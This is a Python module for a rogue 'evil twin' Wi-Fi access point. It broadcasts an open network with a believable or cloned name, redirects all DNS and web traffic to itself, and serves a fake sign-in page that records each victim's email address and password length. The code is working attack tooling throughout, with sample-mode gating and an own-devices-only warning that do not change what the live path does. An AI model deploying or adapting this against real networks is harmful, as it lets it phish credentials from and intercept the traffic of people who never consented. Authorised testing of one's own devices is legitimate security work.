#!/usr/bin/env python3
"""eviltwin: a rogue access point and captive portal, for testing which of
your own devices will join an open network on name alone and what they hand
to its sign-in page.

An open network with no password makes a phone run its captive-portal check,
which pops open whatever sign-in page the network serves. This module stands
that network up: hostapd broadcasts an open SSID (default a believable name
like "Free WiFi"), dnsmasq hands out an address and answers every DNS lookup
with this device's own IP, and a small built-in web server hands back a
generic "sign in to continue" page no matter what site the client asked for.
Anything typed into that page is recorded here: the account name in full,
the password only as a length, never the value itself.

No drawing, no cp0 GUI. main.py (the screens) and cli.py (the JSON CLI) both
import this; neither is imported here.

FAKE / CP0_REAL gate (same pattern as scan.py / recon's backend.py):
  * On the device, with CP0_REAL=1 set, Session actually writes hostapd.conf
    and dnsmasq.conf, spawns both, and starts the portal web server.
  * Headless with no CP0_REAL (a computer, cp0-preview, selftest, cli.py) never
    spawns anything: Session simulates a couple of sample clients joining and
    one sample form submission, so every screen renders with no radio, no
    hostapd/dnsmasq installed and nothing listening on port 80. Force the
    sample anywhere with CP0_FAKE=1 (cli.py always does, on purpose: the CLI
    has no on-screen confirm to sit behind, so it must never go live).
Importing or previewing never needs a radio, root, or either tool installed.

Only run this against access points and client devices you own or are allowed
to test. Standing up a network that imitates someone else's, to catch devices
that are not yours, is illegal in most places.
"""
import os
import re
import shutil
import subprocess
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs

try:
    import cp0
    HEADLESS = bool(cp0.HEADLESS)
except Exception:  # noqa: BLE001
    HEADLESS = os.environ.get("CP0_HEADLESS") == "1"

AP_IP = "192.168.50.1"
DHCP_LO, DHCP_HI = "192.168.50.10", "192.168.50.100"
# A non-root process can't bind port 80, so the portal listens high and an
# iptables rule redirects the clients' port-80 captive-portal check to it.
PORTAL_PORT = 8080


def _redirect_cmd(action, iface):
    """iptables nat rule sending clients' tcp/80 to the portal. action is
    "-A" (add) or "-D" (delete)."""
    return ["sudo", "-n", "iptables", "-t", "nat", action, "PREROUTING",
            "-i", iface, "-p", "tcp", "--dport", "80",
            "-j", "REDIRECT", "--to-ports", str(PORTAL_PORT)]


CHANNELS_24 = ("1", "6", "11")
CHANNELS_5 = ("36", "40", "44", "48")

# Believable open-network names for the teaching case: a phone that sees one
# of these, with no password, runs its captive-portal check and pops the
# sign-in page on its own, no further prompting needed.
SSID_PRESETS = ("Free WiFi", "Airport WiFi", "Cafe Guest")


# ---------------------------------------------------------------- fake gate
def _fake():
    if os.environ.get("CP0_FAKE") == "1":
        return True
    if HEADLESS and os.environ.get("CP0_REAL") != "1":
        return True
    return False


FAKE = _fake()


def mode():
    """'sample' when nothing real can run, 'real' when it's about to."""
    return "sample" if FAKE else "real"


def have(tool):
    return shutil.which(tool) is not None


def channels_for_band(band):
    """The channel choices offered for a band ('2.4' or '5')."""
    return CHANNELS_5 if band == "5" else CHANNELS_24


def supports_5ghz(adapters):
    """True if any adapter in the list can do 5 GHz, so the band step is
    worth showing at all."""
    return any("5" in a.get("bands", ()) for a in adapters)


# ---------------------------------------------------------------- sample data
_FAKE_NEARBY = [
    {"ssid": "home-wifi", "sig": 88, "sec": "wpa2", "chan": "6"},
    {"ssid": "CoffeeBar", "sig": 51, "sec": "open", "chan": "6"},
    {"ssid": "nest-guest", "sig": 40, "sec": "wpa2", "chan": "44"},
]

# A sample roster that joins partway through a sample run, and one sample form
# submission, so the running screen has something to show with no device near
# it and no portal actually listening.
_FAKE_CLIENTS = [
    {"mac": "de:ad:be:ef:00:11", "hostname": "alices-iphone", "t": 2.0},
    {"mac": "de:ad:be:ef:00:21", "hostname": "pixel-7", "t": 5.5},
]
_FAKE_CAPTURE = {"username": "alice", "pass_len": 9, "ip": "192.168.50.11", "t": 7.0}


# ---------------------------------------------------------------- adapters
def _default_route_iface():
    try:
        out = subprocess.run(["ip", "route", "show", "default"], capture_output=True,
                             text=True, timeout=4).stdout
    except Exception:  # noqa: BLE001
        return None
    for line in out.splitlines():
        m = re.search(r"\bdev\s+(\S+)", line)
        if m:
            return m.group(1)
    return None


def _driver(ifname):
    try:
        return os.path.basename(os.readlink("/sys/class/net/%s/device/driver" % ifname))
    except OSError:
        return ""


def _phy_name(ifname):
    """The phy80211 name behind an interface (e.g. 'phy1'), or None."""
    try:
        return os.path.basename(os.path.realpath("/sys/class/net/%s/phy80211" % ifname))
    except OSError:
        return None


def _phy_bands():
    """phy name -> set of bands it supports ('2.4', '5'), from the frequency
    lines `iw phy` lists under each radio's supported-frequencies block.

    NEEDS ON-DEVICE VERIFICATION: band detection from `* NNNN MHz` lines in
    `iw phy` output; the 4900 MHz cutoff between 2.4 and 5 GHz is standard
    but untested against this device's actual `iw` build."""
    res, cur = {}, None
    try:
        out = subprocess.run(["iw", "phy"], capture_output=True, text=True,
                             timeout=8).stdout
    except Exception:  # noqa: BLE001
        return res
    for line in out.splitlines():
        s = line.strip()
        if s.startswith("Wiphy "):
            cur = s.split()[1]
            res[cur] = set()
        elif cur is not None:
            m = re.match(r"\*\s*(\d{4,5})(?:\.\d+)?\s*MHz", s)
            if m:
                res[cur].add("5" if int(m.group(1)) >= 4900 else "2.4")
    return res


def list_adapters():
    """Wi-Fi interfaces as [{ifname, driver, default_route, bands}]. `bands`
    is a tuple of the bands the adapter can broadcast on: ('2.4',) for a
    2.4-only radio (the onboard brcmfmac), ('2.4', '5') for a dual-band USB
    adapter (the Alfa MT7612U). The interface carrying the default route is
    your own uplink; handing that one to hostapd drops your network while
    the twin runs. FAKE returns the onboard radio plus the dual-band Alfa;
    set CP0_FAKE=noext to preview the onboard-only (2.4 GHz only) case.

    NEEDS ON-DEVICE VERIFICATION: this walks /sys/class/net + `ip route`
    rather than `iw dev`, so a non-Wi-Fi NIC with a `wireless/` dir would
    (wrongly) show up; on the actual hardware that doesn't happen."""
    if FAKE:
        if os.environ.get("CP0_FAKE") == "noext":
            return [{"ifname": "wlan0", "driver": "brcmfmac", "default_route": True,
                     "bands": ("2.4",)}]
        return [
            {"ifname": "wlan0", "driver": "brcmfmac", "default_route": True,
             "bands": ("2.4",)},
            {"ifname": "wlan1", "driver": "mt76x2u", "default_route": False,
             "bands": ("2.4", "5")},
        ]
    dflt = _default_route_iface()
    phy_bands = _phy_bands()
    ifaces = []
    try:
        names = sorted(os.listdir("/sys/class/net"))
    except OSError:
        names = []
    for n in names:
        if os.path.isdir("/sys/class/net/%s/wireless" % n):
            bands = tuple(sorted(phy_bands.get(_phy_name(n), {"2.4"})))
            ifaces.append({"ifname": n, "driver": _driver(n), "default_route": n == dflt,
                           "bands": bands or ("2.4",)})
    if not ifaces:
        ifaces = [{"ifname": dflt or "wlan0", "driver": "", "default_route": True,
                   "bands": ("2.4",)}]
    return ifaces


def preferred_adapter(adapters):
    """The adapter to suggest for hostapd: the first one that isn't your
    uplink. Returns (adapter, is_uplink); is_uplink True means the only option
    left is the interface you're using for your own network."""
    for a in adapters:
        if not a["default_route"]:
            return a, False
    return adapters[0], True


def nearby_networks():
    """SSIDs visible right now, so you can clone one instead of typing it.
    FAKE serves a short sample list. Returns [] if nmcli is missing or the
    scan fails; the UI falls back to typing a name.

    NEEDS ON-DEVICE VERIFICATION: nmcli's `-t` field order and escaping."""
    if FAKE:
        return [dict(n) for n in _FAKE_NEARBY]
    if not shutil.which("nmcli"):
        return []
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "SIGNAL,SECURITY,CHAN,SSID",
                              "dev", "wifi", "list", "--rescan", "yes"],
                             capture_output=True, text=True, timeout=20).stdout
    except Exception:  # noqa: BLE001
        return []
    nets = []
    for line in out.splitlines():
        p = [x.replace("\\:", ":") for x in re.split(r"(?<!\\):", line)]
        if len(p) < 4 or not p[3]:
            continue
        nets.append({"sig": int(p[0]) if p[0].isdigit() else 0,
                     "sec": (p[1] or "open").split()[0].lower(),
                     "chan": p[2], "ssid": p[3]})
    nets.sort(key=lambda n: -n["sig"])
    return nets


# ---------------------------------------------------------------- validation
def valid_ssid(s):
    return bool(s) and 0 < len(s) <= 32


def valid_channel(c):
    try:
        return 1 <= int(c) <= 196
    except (TypeError, ValueError):
        return False


# ---------------------------------------------------------------- display helpers
def client_line(c):
    return "%s  %s" % (c.get("mac", "?"), c.get("hostname") or "unknown")


def capture_line(cap):
    """One line for a captured form submission: the username in full, the
    password only as a run of stars sized to its length, never the value."""
    n = cap.get("pass_len", 0)
    stars = "*" * min(n, 12)
    return "%s  %s (%d chars)" % (cap.get("username", "?"), stars or "-", n)


# ---------------------------------------------------------------- screen-flow model
_FLOW = {
    ("idle", "setup_done"): "confirm",
    ("confirm", "start"): "running",
    ("confirm", "cancel"): "idle",
    ("running", "stop"): "idle",
}


def next_screen(screen, event):
    return _FLOW.get((screen, event), screen)


# ---------------------------------------------------------------- config text
def hostapd_conf(ssid, channel, iface, band="2.4"):
    """hostapd.conf for an open AP broadcasting `ssid` on `channel`. No WPA:
    the point is the portal page, and an open network is what most "free
    wifi" / hotel / cafe twins look like.

    band picks hw_mode: 'g' for 2.4 GHz, 'a' for 5 GHz.

    NEEDS ON-DEVICE VERIFICATION: 5 GHz AP mode depends on the device's
    regulatory domain, and several common 5 GHz channels (the 36-48 range
    used here is the non-DFS U-NII-1 block, chosen so this doesn't also need
    radar detection) may still need an explicit country_code=XX line to
    bring the AP up at all."""
    lines = ["interface=%s" % iface, "driver=nl80211", "ssid=%s" % ssid,
             "hw_mode=%s" % ("a" if band == "5" else "g"), "channel=%s" % channel,
             "ignore_broadcast_ssid=0", "auth_algs=1"]
    return "\n".join(lines) + "\n"


def dnsmasq_conf(iface, leasefile):
    """dnsmasq.conf: hands out an address in the AP_IP /24 and answers every
    DNS name with AP_IP, so whatever site a joined device asks for lands on
    the portal instead."""
    return (
        "interface=%s\n"
        "bind-interfaces\n"
        "except-interface=lo\n"
        "listen-address=%s\n"
        "dhcp-range=%s,%s,255.255.255.0,12h\n"
        "dhcp-option=3,%s\n"
        "dhcp-option=6,%s\n"
        "address=/#/%s\n"
        "dhcp-leasefile=%s\n"
    ) % (iface, AP_IP, DHCP_LO, DHCP_HI, AP_IP, AP_IP, AP_IP, leasefile)


# ---------------------------------------------------------------- the portal
PORTAL_HTML = """<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>sign in to continue</title>
<style>body{font-family:sans-serif;max-width:340px;margin:60px auto;padding:0 16px}
input{display:block;width:100%;margin:8px 0;padding:8px;box-sizing:border-box}
button{padding:8px 16px}</style></head><body>
<h3>accept terms &amp; sign in to continue</h3>
<p>this network requires you to sign in before you can browse.</p>
<form method="post" action="/login">
<input name="username" type="email" placeholder="email address" autocomplete="username">
<input name="password" type="password" placeholder="password" autocomplete="current-password">
<button type="submit">accept &amp; sign in</button>
</form>
</body></html>"""

PORTAL_DONE_HTML = """<!doctype html><html><head><meta charset="utf-8">
<title>connected</title></head><body style="font-family:sans-serif;
max-width:340px;margin:80px auto;padding:0 16px">
<h3>you're connected</h3><p>you can close this page.</p></body></html>"""


class _PortalHandler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass  # the session's own log is what matters here

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(PORTAL_HTML.encode("utf-8"))

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0) or 0)
        body = self.rfile.read(length).decode("utf-8", "replace") if length else ""
        fields = parse_qs(body)
        user = (fields.get("username") or [""])[0][:64]
        pw = (fields.get("password") or [""])[0]
        self.server.session._capture(user, len(pw), self.client_address[0])
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(PORTAL_DONE_HTML.encode("utf-8"))


# ---------------------------------------------------------------- session
class Session:
    """One running evil twin: hostapd + dnsmasq + the captive portal, started
    from a single confirm and torn down from a single esc.

    FAKE never writes a file or spawns anything: poll() simulates a couple of
    sample clients joining and one sample form submission on a fixed clock,
    so every screen renders. Real on-device paths are marked NEEDS ON-DEVICE
    VERIFICATION; this device has never been test-driven for real (no
    hostapd/dnsmasq on the Mac this was written on)."""

    def __init__(self, ssid, channel, iface, band="2.4"):
        self.ssid = ssid
        self.channel = channel
        self.iface = iface
        self.band = band
        self.start_t = time.time()
        self.clients = []       # [{mac, hostname}]
        self.captures = []      # [{username, pass_len, ip, t}]
        self.error = None
        self.log = []
        self._lock = threading.Lock()
        self._hostapd = None
        self._dnsmasq = None
        self._portal = None
        self._portal_thread = None
        self._workdir = tempfile.mkdtemp(prefix="eviltwin-")
        self._leasefile = os.path.join(self._workdir, "dnsmasq.leases")
        self._hconf = os.path.join(self._workdir, "hostapd.conf")
        self._dconf = os.path.join(self._workdir, "dnsmasq.conf")
        if FAKE:
            return
        if not have("hostapd") or not have("dnsmasq"):
            self.error = "hostapd / dnsmasq not installed"
            return
        self._write_configs()
        self._start_real()

    @property
    def elapsed(self):
        return time.time() - self.start_t

    def _write_configs(self):
        with open(self._hconf, "w") as f:
            f.write(hostapd_conf(self.ssid, self.channel, self.iface, self.band))
        with open(self._dconf, "w") as f:
            f.write(dnsmasq_conf(self.iface, self._leasefile))
        self.log.append("wrote " + self._hconf)
        self.log.append("wrote " + self._dconf)

    def _start_real(self):
        """NEEDS ON-DEVICE VERIFICATION: the interface needs an address in the
        portal's own /24 before dnsmasq will serve it, and must not still be
        managed by NetworkManager/wpa_supplicant or hostapd will fail to bind
        it. sudo is passwordless on the device (sudo -n), same assumption the
        other wifi apps make."""
        try:
            subprocess.run(["sudo", "-n", "ip", "addr", "add", "%s/24" % AP_IP,
                            "dev", self.iface], capture_output=True, timeout=6)
            subprocess.run(["sudo", "-n", "ip", "link", "set", self.iface, "up"],
                           capture_output=True, timeout=6)
        except Exception as e:  # noqa: BLE001
            self.error = "%s: %s" % (type(e).__name__, e)
            return
        try:
            self._hostapd = subprocess.Popen(
                ["sudo", "-n", "hostapd", self._hconf],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self._dnsmasq = subprocess.Popen(
                ["sudo", "-n", "dnsmasq", "--no-daemon", "--conf-file=" + self._dconf],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception as e:  # noqa: BLE001
            self.error = "%s: %s" % (type(e).__name__, e)
            return
        # hostapd fails fast if the adapter can't be an AP or is still NM-managed;
        # Popen won't raise, so check it's still alive and surface it, not fail mute.
        time.sleep(0.6)
        if self._hostapd.poll() is not None:
            self.error = ("hostapd exited -- is %s a monitor/AP-capable adapter, "
                          "free of NetworkManager?" % self.iface)
            return
        # Redirect clients' tcp/80 to the portal's high port (non-fatal if it fails).
        try:
            r = subprocess.run(_redirect_cmd("-A", self.iface),
                               capture_output=True, text=True, timeout=6)
            if r.returncode != 0:
                self.log.append("portal 80->%d redirect failed: %s"
                                % (PORTAL_PORT, (r.stderr or "").strip()[:60]))
        except Exception as e:  # noqa: BLE001
            self.log.append("portal redirect: %s" % e)
        self._start_portal()

    def _start_portal(self):
        try:
            srv = ThreadingHTTPServer((AP_IP, PORTAL_PORT), _PortalHandler)
        except OSError as e:
            self.log.append("portal: %s" % e)
            return
        srv.session = self
        self._portal = srv
        self._portal_thread = threading.Thread(target=srv.serve_forever, daemon=True)
        self._portal_thread.start()
        self.log.append("portal listening on %s:%d" % (AP_IP, PORTAL_PORT))

    def _capture(self, username, pass_len, ip):
        """Called from the portal's own thread on a form submission. Stores
        the username and the password's length only; the password value
        itself is never kept past this call."""
        with self._lock:
            self.captures.append({"username": username or "(blank)",
                                  "pass_len": pass_len, "ip": ip,
                                  "t": self.elapsed})
        self.log.append("portal: submission from %s" % ip)

    def poll(self):
        """Refresh the client list. Call once a frame; cheap either way."""
        if self.error:
            return
        if FAKE:
            t = self.elapsed
            self.clients = [{"mac": c["mac"], "hostname": c["hostname"]}
                            for c in _FAKE_CLIENTS if t >= c["t"]]
            if t >= _FAKE_CAPTURE["t"] and not self.captures:
                with self._lock:
                    self.captures.append(dict(_FAKE_CAPTURE))
            return
        self.clients = self._read_leases()

    def _read_leases(self):
        """dnsmasq.leases: `<expiry> <mac> <ip> <hostname> <client-id>` per
        line. NEEDS ON-DEVICE VERIFICATION: exact column order can shift
        between dnsmasq builds."""
        try:
            lines = open(self._leasefile, errors="replace").read().splitlines()
        except OSError:
            return self.clients
        out = []
        for ln in lines:
            cols = ln.split()
            if len(cols) >= 4:
                out.append({"mac": cols[1], "hostname": cols[3] if cols[3] != "*" else "unknown"})
        return out

    def raw(self):
        """The log behind the pretty screens: config paths written, process
        start/stop, portal submissions. FAKE always has at least one line."""
        if self.log:
            return list(self.log)
        return ["(sample run: no files written, nothing started)"]

    def stop(self):
        if self._portal is not None:
            try:
                self._portal.shutdown()
            except Exception:  # noqa: BLE001
                pass
            self._portal = None
        for p in (self._hostapd, self._dnsmasq):
            if p is None:
                continue
            try:
                p.terminate()
                p.wait(timeout=1.0)
            except Exception:  # noqa: BLE001
                try:
                    p.kill()
                except Exception:  # noqa: BLE001
                    pass
        self._hostapd = self._dnsmasq = None
        if not FAKE:
            try:
                subprocess.run(_redirect_cmd("-D", self.iface),
                               capture_output=True, timeout=6)
            except Exception:  # noqa: BLE001
                pass
            try:
                subprocess.run(["sudo", "-n", "ip", "addr", "del", "%s/24" % AP_IP,
                                "dev", self.iface], capture_output=True, timeout=6)
            except Exception:  # noqa: BLE001
                pass
        try:
            shutil.rmtree(self._workdir, ignore_errors=True)
        except Exception:  # noqa: BLE001
            pass
